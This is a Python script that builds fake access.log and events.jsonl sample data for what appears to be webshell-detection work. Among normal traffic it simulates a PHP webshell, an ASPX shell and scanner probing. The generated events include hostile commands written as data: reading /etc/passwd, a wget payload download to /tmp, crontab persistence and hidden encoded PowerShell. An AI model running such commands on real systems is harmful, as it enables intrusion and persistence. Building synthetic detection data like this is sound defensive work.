"""Builds the fake sample data (access.log + events.jsonl). All IPs are documentation ranges, all hosts invented."""
import json
import random
from datetime import datetime, timedelta, timezone

random.seed(8)
IST = timezone(timedelta(hours=5, minutes=30))
T0 = datetime(2026, 12, 5, 9, 0, 0, tzinfo=IST)
logs, events = [], []


def log(host, t, ip, method, path, status, size=512, ua="Mozilla/5.0"):
    logs.append((t, '%s - - [%s] "%s %s HTTP/1.1" %d %d "-" "%s" host=%s' % (
        ip, t.strftime("%d/%b/%Y:%H:%M:%S %z"), method, path, status, size, ua, host)))


def ev(host, t, kind, **k):
    d = {"time": t.isoformat(), "host": host, "event": kind}
    d.update(k)
    events.append((t, d))


# normal traffic
pages = ["/", "/index.php", "/about", "/blog/post-1", "/blog/post-2", "/contact", "/static/app.js", "/static/site.css", "/login"]
for i in range(260):
    t = T0 + timedelta(seconds=i * 70 + random.randint(0, 30))
    host = random.choice(["WEB-01", "IIS-01"])
    log(host, t, "192.0.2.%d" % random.randint(100, 140), "GET", random.choice(pages), 200, random.randint(300, 9000))
# legit image upload and deploy
log("WEB-01", T0 + timedelta(minutes=20), "10.20.0.15", "POST", "/wp-admin/async-upload.php", 200)
ev("WEB-01", T0 + timedelta(minutes=20, seconds=1), "file_create", path="/var/www/html/wp-content/uploads/2026/12/team.jpg", user="www-data")
ev("WEB-01", T0 + timedelta(minutes=40), "file_create", path="/var/www/html/wp-content/themes/site/footer.php", user="deploy_svc")
ev("WEB-01", T0 + timedelta(minutes=41), "process", parent="/usr/sbin/apache2", image="/usr/bin/convert", command_line="convert team.jpg -resize 300x300 thumb.jpg", user="www-data")
ev("IIS-01", T0 + timedelta(minutes=45), "process", parent="c:\\windows\\system32\\inetsrv\\w3wp.exe", image="c:\\windows\\system32\\inetsrv\\appcmd.exe", command_line="appcmd list site", user="iis_pool")

# A: linux webshell
a = T0 + timedelta(hours=1, minutes=3)
ip = "203.0.113.45"
log("WEB-01", a - timedelta(minutes=2), ip, "GET", "/wp-content/plugins/fileman/readme.txt", 200, ua="python-requests/2.31")
log("WEB-01", a, ip, "POST", "/wp-content/plugins/fileman/upload.php", 200, 88, ua="python-requests/2.31")
ev("WEB-01", a + timedelta(seconds=1), "file_create", path="/var/www/html/wp-content/uploads/img_cache.php", user="www-data")
cmds = [("id", "id"), ("uname", "uname -a"), ("passwd", "cat /etc/passwd"),
        ("dl", "wget http://198.51.100.9/x.sh -O /tmp/.x"), ("cron", "sh -c 'echo \"* * * * * /tmp/.x\" | crontab -'")]
for k, (q, c) in enumerate(cmds):
    t = a + timedelta(seconds=30 + k * 25)
    log("WEB-01", t, ip, "GET", "/wp-content/uploads/img_cache.php?cmd=%s" % q, 200, 140, ua="python-requests/2.31")
    ev("WEB-01", t + timedelta(seconds=1), "process", parent="/usr/sbin/apache2", image="/bin/sh", command_line=c, user="www-data")
for k in range(12):
    log("WEB-01", a + timedelta(minutes=3, seconds=k * 6), ip, "POST", "/wp-content/uploads/img_cache.php", 200, 900 + k, ua="python-requests/2.31")

# B: windows aspx shell
b = T0 + timedelta(hours=2, minutes=10)
ip = "198.51.100.77"
log("IIS-01", b, ip, "POST", "/upload.aspx", 200, 64, ua="curl/8.4.0")
ev("IIS-01", b + timedelta(seconds=2), "file_create", path="c:\\inetpub\\wwwroot\\uploads\\help.aspx", user="iis_pool")
for k, c in enumerate(["cmd.exe /c whoami", "cmd.exe /c net user", "cmd.exe /c ipconfig /all",
                       "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAG4AbwBwAGUAKQA="]):
    t = b + timedelta(seconds=40 + k * 30)
    log("IIS-01", t, ip, "POST", "/uploads/help.aspx", 200, 300 + k, ua="curl/8.4.0")
    ev("IIS-01", t + timedelta(seconds=1), "process", parent="c:\\windows\\system32\\inetsrv\\w3wp.exe", image="c:\\windows\\system32\\" + c.split()[0], command_line=c, user="iis_pool")

# C: scanner probing
for k, p in enumerate(["/shell.php", "/c99.php", "/wso.php", "/r57.php", "/cmd.aspx", "/b374k.php"]):
    log("WEB-01", T0 + timedelta(hours=3, seconds=k * 3), "192.0.2.50", "GET", p, 404, 200, ua="Nikto/2.5")

logs.sort(key=lambda x: x[0])
events.sort(key=lambda x: x[0])
open("samples/access.log", "w").write("\n".join(l for _, l in logs) + "\n")
open("samples/events.jsonl", "w").write("\n".join(json.dumps(e) for _, e in events) + "\n")
print(len(logs), "log lines,", len(events), "events")
